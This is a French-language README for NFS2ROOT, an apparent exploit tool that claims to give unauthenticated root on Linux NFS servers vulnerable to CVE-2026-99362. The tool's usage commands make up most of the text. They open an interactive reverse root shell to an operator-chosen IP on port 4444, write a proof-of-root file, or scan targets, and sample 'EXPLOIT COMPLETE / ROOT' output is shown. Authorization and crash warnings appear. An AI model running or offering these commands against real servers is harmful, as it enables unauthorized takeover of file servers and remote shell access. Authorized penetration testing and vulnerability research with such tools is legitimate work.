# NFS2ROOT — CVE-2026-99362

Outil de démonstration : il prend le contrôle (**root**) d'un serveur de
fichiers Linux vulnérable à la faille NFS **CVE-2026-99362**, sans aucun compte
ni mot de passe.

> À n'utiliser que sur des machines que vous êtes autorisé à tester.

## Ce que fait l'outil

- se connecte au service NFS du serveur (port 2049) ;
- exploite la faille pour exécuter une commande en tant que root ;
- vous rend soit un **shell root interactif**, soit un simple **fichier de
  preuve** (`uid=0`) ;
- en mode `scan`, vérifie seulement si le serveur est vulnérable, sans tenter
  le root.

Testé sur Debian 11. L'opération prend de quelques secondes à une minute.

## Lancer

Prérequis : Python 3 sur votre machine, le port 2049 du serveur joignable, et
un dossier NFS exporté accessible en écriture (par défaut `/srv/nfs/shared`).

### Shell root interactif

```sh
./nfs2root.py <serveur> --shell-host <votre-ip> --shell-port 4444
```

Remplacez `<serveur>` par l'adresse de la cible et `<votre-ip>` par une adresse
que la cible peut joindre. Le shell s'ouvre directement dans le terminal : pas
besoin de `nc`, et ne lancez rien vous-même sur le port 4444.

### Preuve de root (sans shell)

```sh
./nfs2root.py <serveur>
```

Affiche un grand `EXPLOIT COMPLETE / ROOT` avec `uid=0(root)`.

### Vérifier si le serveur est vulnérable

```sh
./nfs2root.py <serveur> scan
```

### Si le dossier NFS n'est pas /srv/nfs/shared

```sh
./nfs2root.py <serveur> --export /chemin/du/dossier
```

`--help` liste les quelques options utiles ; `--verbose` affiche le détail.

## Résultat

Un succès ressemble à :

```
EXPLOIT COMPLETE
ROOT
uid=0(root) ...
```

En cas d'échec, l'outil l'indique clairement et s'arrête.

## Avertissement

Usage réservé aux tests autorisés. L'exploitation peut faire planter le serveur
cible : utilisez une machine de test, pas une production.
